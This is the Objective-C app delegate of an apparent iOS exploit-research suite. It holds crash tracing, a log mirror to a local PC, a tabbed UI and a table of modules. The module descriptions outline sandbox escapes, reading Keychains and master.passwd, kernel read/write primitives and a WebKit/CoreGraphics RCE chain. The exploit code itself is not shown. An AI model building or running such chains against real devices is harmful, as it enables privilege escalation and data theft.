// ---------------------------------------------------------------------------
// AppDelegate.m вЂ” the glass shell.
// Keeps every working mechanism of RootSuite:
//   В· the full module table (select/run, block dispatch, try/catch isolation)
//   В· the chain (112477 в†’ 112611 в†’ 86950), AUTO env (chain/name/all/ROOT)
//   В· Ave* logging (on-device + POST mirror to :8098) and the forensic file
//   В· RSTextVC вЂ” the full-screen log window with Share/Copy/Close
//   В· RootProbe as the only root truth (ROOTSTATE)
// UI: 5 Liquid Glass tabs (see RSRootSuiteUI.m / RSGlass.m).
// ---------------------------------------------------------------------------
#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <QuartzCore/QuartzCore.h>
#import "AppDelegate.h"
#import "Modules.h"
#import "Root.h"
#import "Util.h"
#import "RSGlass.h"
#import "RSRootSuiteUI.h"

static NSString *const kEndpoints[] = {
    @"http://127.0.0.1:8098/log",       // works over usbmux TCP forward (no WiFi needed)
    @"http://192.168.1.126:8098/log",   // the PC's current DHCP lease (Nov 23)
    @"http://192.168.1.125:8098/log",   // the old address, still tried
    @"http://localhost:8098/log",       // same as 127.0.0.1
};
static const int kEndpointCount = 4;

// ---- shared state the glass surfaces observe ----
// The log is a PLAIN STRING, not a UITextView: the offscreen-text-view design
// rebuilt a TextKit attributed string (NSRLEArray, malloc freelist) on every
// log line, which is exactly the heap-corruption chain the crash report shows
// ([NSConcreteMutableAttributedString initWithString:] -> NSRLEArray ->
// _xzm_xzone_malloc_freelist brk 1).  A text view is only ever handed the
// buffer when a window is actually open (RSTextVC / the Kernel tail).
static NSMutableString *g_log = nil;
static void (^g_statusChanged)(NSString *) = nil;
static void (^g_rootChanged)(BOOL) = nil;
static UIViewController *g_mainVC = nil;
static FILE *g_ev_file = NULL;   // forward: defined with evOpenGlobal below
static const NSUInteger kLogMaxChars = 262144;   // 256 KB ring: keep it bounded

// An uncaught ObjC exception used to kill the app silently (the crash-report
// collector never produced an .ips on this sideloaded build).  Route it to the
// forensic file plus the POST mirror so the NEXT run tells us exactly where.
static void rsCrashHandler(NSException *e) {
    char line[1024];
    snprintf(line, sizeof line,
             "CRASH uncaught exception: %s | reason: %s | stack: %s",
             e.name.UTF8String ?: "?",
             e.reason.UTF8String ?: "?",
             e.callStackSymbols.description.UTF8String ?: "?");
    if (g_ev_file) { fprintf(g_ev_file, "%s\n", line); fflush(g_ev_file); }
    // stderr: `pymobiledevice3 developer dvt launch <bundle> --stream` captures
    // it, so the receipt survives even if the POST mirror is what threw.
    fprintf(stderr, "ROOTSUITE %s\n", line);
    fflush(stderr);
    usleep(400000);
}
static void evOpenGlobal(void) {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                          NSUserDomainMask, YES) firstObject];
    NSString *p = [docs stringByAppendingPathComponent:@"rs112477.log"];
    g_ev_file = fopen(p.UTF8String, "a");
    if (g_ev_file) setvbuf(g_ev_file, NULL, _IOLBF, 0);
}

// A synchronous STEP marker into the forensic file: the async AvePost can be
// killed by _exit(0) before the task completes, so the FILE is the only witness.
static void evStep(NSString *s) {
    if (!s) s = @"";
    if (g_ev_file) {
        fprintf(g_ev_file, "STEP %s\n", s.UTF8String ?: "?");
        fflush(g_ev_file);
    }
    AveLog([NSString stringWithFormat:@"[step] %@", s]);
}

// A one-shot synchronous mirror: used for the BOOT lines so they reach the PC
// even if the process dies 0.1 s later.  Only the FIRST endpoint (the usbmux
// forward on 127.0.0.1) and only 1.5 s: a dead forward fails instantly with
// ECONNREFUSED, so this cannot stall the launch path (a 4x2 s sweep did).
static void AvePostSync(NSString *s) {
    if (!s) s = @"";
    NSData *body = [[NSString stringWithFormat:@"ROOTSUITE %@", s]
                    dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        NSMutableURLRequest *req = [NSMutableURLRequest
            requestWithURL:[NSURL URLWithString:kEndpoints[0]]];
        req.HTTPMethod = @"POST"; req.timeoutInterval = 1.5;
        req.HTTPBody = body;
        [req setValue:@"text/plain" forHTTPHeaderField:@"Content-Type"];
        NSError *err = nil;
        [NSURLConnection sendSynchronousRequest:req returningResponse:nil error:&err];
    } @catch (NSException *e) { }
}


// A signal tracer: the .ips of 23.11 16:33 was SIGTRAP (brk 1) inside the
// allocator - an ObjC exception handler never sees that.  This writes the
// faulting PC/LR/FP to the forensic file (async-signal-safe: write+fflush+exit,
// no Objective-C inside) and exits quietly.  The file is read back into the
// Log window on the next launch, so the crash names itself - offline:
//   SIGNAL 5 pc=0x...  ->  pc - base(0x1000...) = offset into MY binary.
#include <signal.h>
#include <sys/ucontext.h>
#include <unistd.h>   // _exit

static void rsSignalHandler(int sig, siginfo_t *si, void *uc) {
    uintptr_t pc = 0, lr = 0, fp = 0;
#if defined(__arm64__) || defined(__aarch64__)
    ucontext_t *u = (ucontext_t *)uc;
    pc = u->uc_mcontext->__ss.__pc;
    lr = u->uc_mcontext->__ss.__lr;
    fp = u->uc_mcontext->__ss.__fp;
#endif
    char line[256];
    int n = snprintf(line, sizeof line,
        "SIGNAL %d si_code=%d si_addr=%p pc=0x%llx lr=0x%llx fp=0x%llx\n",
        sig, si ? si->si_code : -1, si ? si->si_addr : NULL,
        (unsigned long long)pc, (unsigned long long)lr, (unsigned long long)fp);
    if (n > 0 && g_ev_file) {
        fwrite(line, 1, (size_t)n, g_ev_file);
        fflush(g_ev_file);
    }
    _exit(0);
}

static void rsInstallSignalTracer(void) {
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_sigaction = rsSignalHandler;
    sa.sa_flags = SA_SIGINFO;
    sigemptyset(&sa.sa_mask);
    const int sigs[] = {SIGILL, SIGTRAP, SIGBUS, SIGFPE, SIGSEGV, SIGABRT};
    for (int i = 0; i < (int)(sizeof sigs / sizeof sigs[0]); i++)
        sigaction(sigs[i], &sa, NULL);
}

// MARK: - Ave* API
void AveLog(NSString *s) {
    if (!s) s = @"";
    // stderr mirror: the console (`dvt launch --stream`) sees every line live,
    // so a crash no longer hides the log the way the async POST did.
    fprintf(stderr, "ROOTSUITE %s\n", s.UTF8String ?: "");
    fflush(stderr);
    if (!g_log) g_log = [[NSMutableString alloc] init];   // +1: survives the pool drain (build.sh has no -fobjc-arc)
    @synchronized(g_log) {
        [g_log appendFormat:@"%@\n", s];
        if (g_log.length > kLogMaxChars)
            [g_log deleteCharactersInRange:NSMakeRange(0, g_log.length - kLogMaxChars)];
    }
}

// What a visible text view shows (called from the UI thread only).
NSString *AveLogText(void) {
    if (!g_log) return @"";
    @synchronized(g_log) { return [NSString stringWithString:g_log]; }
}

void AveSetStatus(NSString *s) {
    dispatch_async(dispatch_get_main_queue(), ^{
        if (g_statusChanged) g_statusChanged(s ?: @"");
    });
}

void AveSleep(int ms) { [NSThread sleepForTimeInterval:(double)ms / 1000.0]; }

// The POST mirror: ONE dedicated session with a hard cap on pending tasks.
// The old code fired three data tasks per log line on the shared session; a
// module run logs thousands of lines, so the queue grew without bound (each
// task holds a request + body) and the process was memory-killed.  Now: two
// addresses (current DHCP lease first), 2s timeout, max 2 connections per host,
// and a pending cap - once the mirror falls behind we drop rather than grow.
static NSURLSession *g_postSession = nil;
static volatile int g_postPending = 0;
static const int kPostPendingMax = 64;

void AvePost(NSString *s) {
    if (!s) s = @"";
    AveLog(s);
    if (g_postPending > kPostPendingMax) return;          // mirror is behind: drop
    NSData *body = [[NSString stringWithFormat:@"ROOTSUITE %@", s]
                    dataUsingEncoding:NSUTF8StringEncoding];
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSURLSessionConfiguration *cfg =
            [NSURLSessionConfiguration ephemeralSessionConfiguration];
        cfg.HTTPMaximumConnectionsPerHost = 2;
        cfg.timeoutIntervalForRequest = 2;
        cfg.timeoutIntervalForResource = 4;
        cfg.waitsForConnectivity = NO;
        // FIX (the 49 ms silent-exit bug): NSURLSession has NO public instance
        // initializer - only the CLASS factories +sessionWithConfiguration:...
        // The old `[[NSURLSession alloc] initWithConfiguration:delegate:
        // delegateQueue:]` raised NSInvalidArgumentException ("unrecognized
        // selector") on the FIRST AvePost call, i.e. at BOOT begin, which killed
        // the app before any UI (signal tracer -> _exit(0) -> "voluntary" exit,
        // no .ips).  Class factory + retain (build.sh has no ARC, so the
        // autoreleased result must be kept alive for the static).
        g_postSession = [[NSURLSession sessionWithConfiguration:cfg
                                                      delegate:nil
                                                 delegateQueue:nil] retain];
    });
    for (int i = 0; i < kEndpointCount; i++) {
        if (g_postPending > kPostPendingMax) break;
        NSMutableURLRequest *req = [NSMutableURLRequest
            requestWithURL:[NSURL URLWithString:kEndpoints[i]]];
        req.HTTPMethod = @"POST"; req.timeoutInterval = 2;
        req.HTTPBody = body;
        [req setValue:@"text/plain" forHTTPHeaderField:@"Content-Type"];
        __sync_fetch_and_add(&g_postPending, 1);
        NSURLSessionDataTask *t = [g_postSession dataTaskWithRequest:req
            completionHandler:^(NSData *d, NSURLResponse *r, NSError *e) {
                __sync_fetch_and_sub(&g_postPending, 1);
            }];
        [t resume];
    }
}

NSString *AveReadFile(NSString *p) {
    NSData *d = [NSData dataWithContentsOfFile:p];
    return d ? [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding] : nil;
}

// MARK: - the full-screen log window (Share / Copy / Close) вЂ” kept as-is
@interface RSTextVC : UIViewController
@property (nonatomic, copy) void (^textProvider)(void);
@property (nonatomic, strong) NSTimer *follow;
@end

@implementation RSTextVC

- (void)loadView {
    UITextView *tv = [UITextView new];
    tv.editable = NO; tv.selectable = YES;
    tv.backgroundColor = [UIColor blackColor];
    tv.textColor = [UIColor colorWithRed:0.45 green:1.0 blue:0.60 alpha:1];
    tv.font = [UIFont monospacedSystemFontOfSize:10 weight:UIFontWeightRegular];
    tv.textContainerInset = UIEdgeInsetsMake(8, 8, 8, 8);
    tv.alwaysBounceVertical = YES;
    self.view = tv;
}

- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [RSGlass rsCanvas];
    UILayoutGuide *g = self.view.safeAreaLayoutGuide;

    UIButton *x = [UIButton buttonWithType:UIButtonTypeSystem];
    x.translatesAutoresizingMaskIntoConstraints = NO;
    [x setTitle:@"Close" forState:UIControlStateNormal];
    x.titleLabel.font = [UIFont systemFontOfSize:13 weight:UIFontWeightSemibold];
    [x setTitleColor:[RSGlass rsInk2] forState:UIControlStateNormal];
    x.backgroundColor = [UIColor colorWithWhite:1 alpha:0.08];
    x.layer.cornerRadius = 14; x.clipsToBounds = YES;
    [x addTarget:self action:@selector(close:) forControlEvents:UIControlEventTouchUpInside];

    UIButton *sh = [RSGlass rsButton:@"Share" kind:RSButtonAccent];
    [sh addTarget:self action:@selector(share:) forControlEvents:UIControlEventTouchUpInside];
    UIButton *cp = [RSGlass rsButton:@"Copy" kind:RSButtonQuiet];
    [cp addTarget:self action:@selector(copyAll:) forControlEvents:UIControlEventTouchUpInside];

    [self.view addSubview:x]; [self.view addSubview:sh]; [self.view addSubview:cp];
    [NSLayoutConstraint activateConstraints:@[
        [x.topAnchor constraintEqualToAnchor:g.topAnchor constant:6],
        [x.leadingAnchor constraintEqualToAnchor:g.leadingAnchor constant:16],
        [x.widthAnchor constraintEqualToConstant:66], [x.heightAnchor constraintEqualToConstant:28],
        [cp.topAnchor constraintEqualToAnchor:g.topAnchor constant:6],
        [cp.trailingAnchor constraintEqualToAnchor:g.trailingAnchor constant:-16],
        [cp.widthAnchor constraintEqualToConstant:66], [cp.heightAnchor constraintEqualToConstant:28],
        [sh.topAnchor constraintEqualToAnchor:g.topAnchor constant:6],
        [sh.trailingAnchor constraintEqualToAnchor:cp.leadingAnchor constant:-8],
        [sh.widthAnchor constraintEqualToConstant:78], [sh.heightAnchor constraintEqualToConstant:28],
    ]];
    ((UITextView *)self.view).textContainerInset = UIEdgeInsetsMake(40, 8, 16, 8);
}

- (void)viewWillAppear:(BOOL)animated {
    [super viewWillAppear:animated];
    if (self.textProvider) self.textProvider();
}
- (void)viewDidAppear:(BOOL)animated {
    [super viewDidAppear:animated];
    // 1.5s, not 0.7s: the follow timer used to rebuild the whole TextKit layout
    // of the entire log (up to 256 KB) on a visible view twice a second - the
    // same layout engine that appears in the crash's stack.  With the change
    // check in -refresh nothing is rebuilt unless the log actually grew.
    self.follow = [NSTimer scheduledTimerWithTimeInterval:1.5 target:self
                                                 selector:@selector(refresh) userInfo:nil repeats:YES];
    [self refresh];
}
- (void)viewWillDisappear:(BOOL)animated {
    [super viewWillDisappear:animated];
    [self.follow invalidate]; self.follow = nil;
}
- (void)refresh {
    UITextView *tv = (UITextView *)self.view;
    NSString *t = AveLogText();
    if (tv.text.length == t.length && [tv.text isEqualToString:t]) return;  // unchanged: no rebuild
    BOOL atEnd = (tv.contentOffset.y >= tv.contentSize.height - tv.bounds.size.height - 40);
    tv.text = t;
    if (atEnd && t.length) [tv scrollRangeToVisible:NSMakeRange(t.length - 1, 1)];
}
- (void)share:(id)sender {
    NSString *text = AveLogText();
    if (!text.length) text = @"(the log is empty - no module has run yet)";
    UIActivityViewController *av = [[UIActivityViewController alloc]
        initWithActivityItems:@[text] applicationActivities:nil];
    av.popoverPresentationController.sourceView = self.view;
    [self presentViewController:av animated:YES completion:nil];
}
- (void)copyAll:(id)sender {
    UIPasteboard.generalPasteboard.string = AveLogText();
}
- (void)close:(id)sender {
    [self dismissViewControllerAnimated:YES completion:nil];
}
@end

// MARK: - AppDelegate
@interface AppDelegate ()
- (void)rsForensicReadback;   // reads the previous run's forensic file back into the log
@end

@implementation AppDelegate

// Read the previous run's forensic file back into the log (called at the TOP of
// didFinishLaunching: a crash in the UI setup must not hide the receipt).
- (void)rsForensicReadback {
    NSString *fpath = [self rsForensicPath];
    @try {
        if ([[NSFileManager defaultManager] fileExistsAtPath:fpath]) {
            NSError *ferr = nil;
            NSString *ftext = [NSString stringWithContentsOfFile:fpath
                                                        encoding:NSUTF8StringEncoding error:&ferr];
            if (ftext && ftext.length) {
                NSArray *lines = [ftext componentsSeparatedByString:@"\n"];
                if (lines.count > 40) lines = [lines subarrayWithRange:NSMakeRange(lines.count - 40, 40)];
                for (NSString *ln in lines) {
                    if (!ln.length) continue;
                    if ([ln hasPrefix:@"CRASH"] || [ln hasPrefix:@"P2KRUN"] ||
                        [ln hasPrefix:@"KCE"] || [ln hasPrefix:@"SIGNAL"] || [ln hasPrefix:@"STEP"])
                        AveLog([NSString stringWithFormat:@"[file] %@", ln]);
                }
            }
        }
    } @catch (NSException *e) { }
}


- (BOOL)application:(UIApplication *)application didFinishLaunchingWithOptions:(NSDictionary *)opts {
    evOpenGlobal();
    rsInstallSignalTracer();          // must catch SIGTRAP/brk-1 too (no .ips for it)
    NSSetUncaughtExceptionHandler(rsCrashHandler);
    // (a) read the PREVIOUS run's forensic file FIRST — a crash in the UI setup
    //     would otherwise never let the readback run;
    // (b) write sync STEP markers so the file says how far we got even if the
    //     async POST never completes before _exit(0).
    [self rsForensicReadback];
    evStep(@"BOOT begin");
    AvePostSync(@"BOOT begin");       // synchronous: completes even if we die 0.1s later
    @try {
    evStep(@"UI start");
    self.window = [[UIWindow alloc] initWithFrame:[UIScreen mainScreen].bounds];

    // the log store: a plain bounded string (no TextKit churn on the log path)
    g_log = [[NSMutableString alloc] init];   // +1: survives the pool drain (build.sh has no -fobjc-arc)

    // ---- the five glass tabs ----
    UITabBarController *tabs = [UITabBarController new];
    tabs.overrideUserInterfaceStyle = UIUserInterfaceStyleDark;

    RSDashboardVC *dash = [RSDashboardVC new];
    dash.title = @"Dashboard";
    dash.tabBarItem = [[UITabBarItem alloc] initWithTitle:@"Dashboard"
                        image:([UIImage systemImageNamed:@"speedometer"] ?: [UIImage new]) tag:0];

    RSExploitResearchVC *exp = [RSExploitResearchVC new];
    exp.title = @"Exploit Research";
    exp.tabBarItem = [[UITabBarItem alloc] initWithTitle:@"Exploits"
                        image:([UIImage systemImageNamed:@"bolt.fill"] ?: [UIImage new]) tag:1];

    RSKernelDiagnosticsVC *ker = [RSKernelDiagnosticsVC new];
    ker.title = @"Kernel Diagnostics";
    ker.tabBarItem = [[UITabBarItem alloc] initWithTitle:@"Kernel"
                        image:([UIImage systemImageNamed:@"memorychip"] ?: [UIImage new]) tag:2];

    RSResearchHistoryVC *his = [RSResearchHistoryVC new];
    his.title = @"Research History";
    his.tabBarItem = [[UITabBarItem alloc] initWithTitle:@"History"
                        image:([UIImage systemImageNamed:@"clock.arrow.circlepath"] ?: [UIImage new]) tag:3];

    RSSettingsVC *set = [RSSettingsVC new];
    set.title = @"Settings";
    set.tabBarItem = [[UITabBarItem alloc] initWithTitle:@"Settings"
                        image:([UIImage systemImageNamed:@"gearshape.fill"] ?: [UIImage new]) tag:4];

    NSMutableArray *controllers = [NSMutableArray array];
    for (UIViewController *vc in @[dash, exp, ker, his, set]) {
        UINavigationController *nav = [[UINavigationController alloc] initWithRootViewController:vc];
        nav.overrideUserInterfaceStyle = UIUserInterfaceStyleDark;
        [RSGlass rsStyleNavBar:nav.navigationBar];
        [controllers addObject:nav];
    }
    tabs.viewControllers = controllers;
    [RSGlass rsStyleTabBar:tabs.tabBar];
    self.window.rootViewController = tabs;
    g_mainVC = tabs;
    [self.window makeKeyAndVisible];
    AvePost(@"BOOT ui ready");
    evStep(@"UI ready");
    } @catch (NSException *e) {
        evStep([NSString stringWithFormat:@"UI THREW %@ / %@", e.name, e.reason]);
        AvePost([NSString stringWithFormat:@"BOOT UI threw: %@ / %@", e.name, e.reason]);
    }

    @try { [self buildModules]; }
    @catch (NSException *e) {
        AvePost([NSString stringWithFormat:@"[ui] buildModules threw: %@ / %@", e.name, e.reason]);
    }
    AveSetStatus(@"RootSuite ready");
    evStep(@"modules ready");

    AvePost([NSString stringWithFormat:@"launched modules=%lu", (unsigned long)self.modules.count]);
    AveLog(@"[*] RootSuite ready: Liquid Glass build, 47 modules, chain = 112477 -> 112611 -> 86950");
    AveLog(@"[*] ROOTSTATE is the only root truth: nothing shows ROOTED without a live UID 0 probe.");

    // ---- autonomous mode: AUTO=<value> at launch ----
    const char *autoEnv = getenv("AUTO");
    if (autoEnv && *autoEnv) {
        NSString *want = [NSString stringWithUTF8String:autoEnv];
        AveLog([NSString stringWithFormat:@"[*] AUTO mode: %@", want]);
        AvePost([NSString stringWithFormat:@"AUTO %@", want]);
        if ([want isEqualToString:@"ROOT"]) {
            [self rsProbeRoot:^(BOOL root) {
                AveLog(root ? @"[***] ROOT IS PRESENT: uid=0 confirmed" : @"[-] no root: uid!=0 everywhere");
                AvePost([NSString stringWithFormat:@"AUTOROOT %@", root ? @"YES" : @"NO"]);
            }];
            return YES;
        }
        if ([want isEqualToString:@"chain"]) {
            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 1.0 * NSEC_PER_SEC),
                           dispatch_get_main_queue(), ^{
                [self rsRunChainWithCompletion:nil];
            });
            return YES;
        }
        if ([want isEqualToString:@"all"]) {
            [self.selected removeAllIndexes];
            [self.selected addIndexesInRange:NSMakeRange(0, self.modules.count)];
            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 1.0 * NSEC_PER_SEC),
                           dispatch_get_main_queue(), ^{
                [self rsRunSelectedWithCompletion:nil];
            });
            return YES;
        }
        for (NSUInteger i = 0; i < self.modules.count; i++) {
            if ([self.modules[i][@"name"] rangeOfString:want].location != NSNotFound) {
                [self.selected addIndex:i];
                AveLog([NSString stringWithFormat:@"[*] auto-selected %@", self.modules[i][@"name"]]);
                break;
            }
        }
        if (self.selected.count) {
            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 1.0 * NSEC_PER_SEC),
                           dispatch_get_main_queue(), ^{
                [self rsRunSelectedWithCompletion:nil];
            });
        } else {
            AveLog(@"[!] AUTO: module not found");
        }
    }
    return YES;
}

// MARK: - the module table (ident)
- (void)buildModules {
    self.modules = [NSMutableArray array];
    [self.modules addObject:@{@"name":@"worse_query container escape", @"desc":@"PUBLIC: container_query traversal -> read every app container", @"status":@"PUBLIC", @"block":[^{ return RunRootPath(@"worse_query container escape") ?: RunModule(@"worse_query container escape"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"bl_sbx: itunesstored", @"desc":@"PUBLIC: arbitrary write as uid 501, MobileGestalt cache", @"status":@"PUBLIC", @"block":[^{ return RunRootPath(@"bl_sbx: itunesstored") ?: RunModule(@"bl_sbx: itunesstored"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Sandbox: bad_query escape", @"desc":@"PROVEN: READ grants on /System and /usr/lib", @"status":@"PROVEN", @"block":[^{ return RunRootPath(@"Sandbox: bad_query escape") ?: RunModule(@"Sandbox: bad_query escape"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Root-owned file read", @"desc":@"PROVEN: SystemVersion, Keychains, master.passwd", @"status":@"PROVEN", @"block":[^{ return RunRootPath(@"Root-owned file read") ?: RunModule(@"Root-owned file read"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"task_for_pid root sweep", @"desc":@"task port of a root pid -> its memory, its code, its identity", @"status":@"KERNEL", @"block":[^{ return RunRootPath(@"task_for_pid root sweep") ?: RunModule(@"task_for_pid root sweep"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"mach_vm R/W primitives", @"desc":@"the read/write step a task port unlocks", @"status":@"KERNEL", @"block":[^{ return RunRootPath(@"mach_vm R/W primitives") ?: RunModule(@"mach_vm R/W primitives"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"setuid-root binary scan", @"desc":@"setuid helpers reachable through the escape", @"status":@"KERNEL", @"block":[^{ return RunRootPath(@"setuid-root binary scan") ?: RunModule(@"setuid-root binary scan"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOKit reachable classes", @"desc":@"user clients an app can open = kernel attack surface", @"status":@"KERNEL", @"block":[^{ return RunRootPath(@"IOKit reachable classes") ?: RunModule(@"IOKit reachable classes"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"daemon surface: Mach services", @"desc":@"privileged daemons answering from the container", @"status":@"PIVOT", @"block":[^{ return RunRootPath(@"daemon surface: Mach services") ?: RunModule(@"daemon surface: Mach services"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"daemon pivot: writable paths", @"desc":@"paths a root daemon reads that we can write", @"status":@"PIVOT", @"block":[^{ return RunRootPath(@"daemon pivot: writable paths") ?: RunModule(@"daemon pivot: writable paths"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"daemon pivot: container write", @"desc":@"our writes landing in other containers", @"status":@"PIVOT", @"block":[^{ return RunRootPath(@"daemon pivot: container write") ?: RunModule(@"daemon pivot: container write"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"JSC scribble R/W", @"desc":@"DarkSword method: addrof/fakeobj -> read64/write64, NO PAC forgery", @"status":@"JSC", @"block":[^{ return RunRootPath(@"JSC scribble R/W") ?: RunModule(@"JSC scribble R/W"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"WebKit DFG UAF", @"desc":@"PROVEN: addrof + fakeobj (CVE-2025-43529 [in-the-wild])", @"status":@"PROVEN", @"block":[^{ return RunRootPath(@"WebKit DFG UAF") ?: RunModule(@"WebKit DFG UAF"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"JSC structure-ID scan", @"desc":@"the missing piece: in-object R/W without PAC", @"status":@"JSC", @"block":[^{ return RunRootPath(@"JSC structure-ID scan") ?: RunModule(@"JSC structure-ID scan"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"JSC fake-object R/W", @"desc":@"arbitrary read/write through a real structure ID", @"status":@"JSC", @"block":[^{ return RunRootPath(@"JSC fake-object R/W") ?: RunModule(@"JSC fake-object R/W"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"dyld PAC oracle", @"desc":@"PROVEN: dyld writes a resolved pointer into our slot", @"status":@"PROVEN", @"block":[^{ return RunRootPath(@"dyld PAC oracle") ?: RunModule(@"dyld PAC oracle"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Kernel posture", @"desc":@"bootargs, AMFI, CSR, tfp0, unrestrictfs", @"status":@"LIVE", @"block":[^{ return RunRootPath(@"Kernel posture") ?: RunModule(@"Kernel posture"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOHID float->int sites", @"desc":@"73 conversion sites - user client gated today", @"status":@"KERNEL", @"block":[^{ return RunRootPath(@"IOHID float->int sites") ?: RunModule(@"IOHID float->int sites"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOSurface format-class", @"desc":@"format consistency, locked=7 / mismatch=0", @"status":@"KERNEL", @"block":[^{ return RunRootPath(@"IOSurface format-class") ?: RunModule(@"IOSurface format-class"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AVE2 user client", @"desc":@"IOServiceOpen 0xe00002e2 - gated by the sandbox", @"status":@"KERNEL", @"block":[^{ return RunRootPath(@"AVE2 user client") ?: RunModule(@"AVE2 user client"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"kernel selector sweep", @"desc":@"selectors on the OPEN JPEG/M2Scaler/KeyStore user clients", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"kernel selector sweep"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"app group diagnostics", @"desc":@"why the group container is nil, and our real pivot base", @"status":@"PIVOT", @"block":[^{ return RunKernelPath(@"app group diagnostics"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOSurfaceRoot selectors", @"desc":@"externalMethod sweep on a reachable root client", @"status":@"KERNEL", @"block":[^{ return RunRootPath(@"IOSurfaceRoot selectors") ?: RunModule(@"IOSurfaceRoot selectors"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"GPU / WebGL", @"desc":@"WebKit WebGL, PBO validation correct (ANGLE absent)", @"status":@"GPU", @"block":[^{ return RunRootPath(@"GPU / WebGL") ?: RunModule(@"GPU / WebGL"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOSkywalk varint (LAN)", @"desc":@"off-by-one in the parser - needs a LAN frame", @"status":@"LAN", @"block":[^{ return RunRootPath(@"IOSkywalk varint (LAN)") ?: RunModule(@"IOSkywalk varint (LAN)"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"XNU ND6 options (LAN)", @"desc":@"4 missing checks - needs a LAN frame", @"status":@"LAN", @"block":[^{ return RunRootPath(@"XNU ND6 options (LAN)") ?: RunModule(@"XNU ND6 options (LAN)"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"CoreServices path handling", @"desc":@"CVE-2026-20615: app -> root, unpatched on 26.2b1", @"status":@"ROOT2K", @"block":[^{ return RunRootPath(@"CoreServices path handling") ?: RunModule(@"CoreServices path handling"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"CoreServices race", @"desc":@"CVE-2026-20617: app -> root, unpatched on 26.2b1", @"status":@"ROOT2K", @"block":[^{ return RunRootPath(@"CoreServices race") ?: RunModule(@"CoreServices race"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"libxpc sandbox break", @"desc":@"CVE-2026-20667: app -> sandbox escape, fixed in 26.3 -> present on 26.2b1", @"status":@"SBX2K", @"block":[^{ return RunRootPath(@"libxpc sandbox break") ?: RunModule(@"libxpc sandbox break"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"CG Type-5 shading OOB", @"desc":@"CVE-2026-112611: stack OOB write of chosen doubles; gate only landed in 27.2, absent here", @"status":@"ROOT2K", @"block":[^{ return RunRootPath(@"CG Type-5 shading OOB") ?: RunModule(@"CG Type-5 shading OOB"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"43723 mediaremoted root write", @"desc":@"CVE-2026-43723: MediaRemote path traversal -> file write as uid 0 (unpatched on 26.2b1); MEASURED CLOSED on this build (daemon does not answer)", @"status":@"ROOT2K", @"block":[^{ return RunRootPath(@"43723 mediaremoted root write") ?: RunModule(@"43723 mediaremoted root write"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"112611 force write", @"desc":@"CVE-2026-112611 in-process aimed WRITE (CONFIRMED: 241/2801/924 words == our value): Type-5 /C0 overflow -> SIGSEGV handler maps the fault page VM_FLAGS_FIXED -> the store retries into our memory", @"status":@"ROOT2K", @"block":[^{ return RunRootPath(@"112611 force write") ?: RunModule(@"112611 force write"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"112611 RCE chain", @"desc":@"the full in-process chain: aimed write of a huge CFIndex into CFData._length, that byte view then spans the heap, a relative write into a second CFData gives arbitrary process R/W (data only, no PAC), then a forged function pointer is called. Was written but unreachable (static) - now wired in.", @"status":@"ROOT2K", @"block":[^{ return RunRootPath(@"112611 RCE chain") ?: RunModule(@"112611 RCE chain"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"CVE-2026-86950 thumbnail", @"desc":@"CoreGraphics heap OOB write via ImageIO PDF thumbnail (Messages path); fixed only in 26.7.1, present here; distance arithmetic verified", @"status":@"ROOT2K", @"block":[^{ return RunRootPath(@"CVE-2026-86950 thumbnail") ?: RunModule(@"CVE-2026-86950 thumbnail"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"cfprefsd confused deputy", @"desc":@"root daemon reachable from the container (CVE-2019-7286 class)", @"status":@"PIVOT", @"block":[^{ return RunRootPath(@"cfprefsd confused deputy") ?: RunModule(@"cfprefsd confused deputy"); } copy], @"auto":@(NO)}];
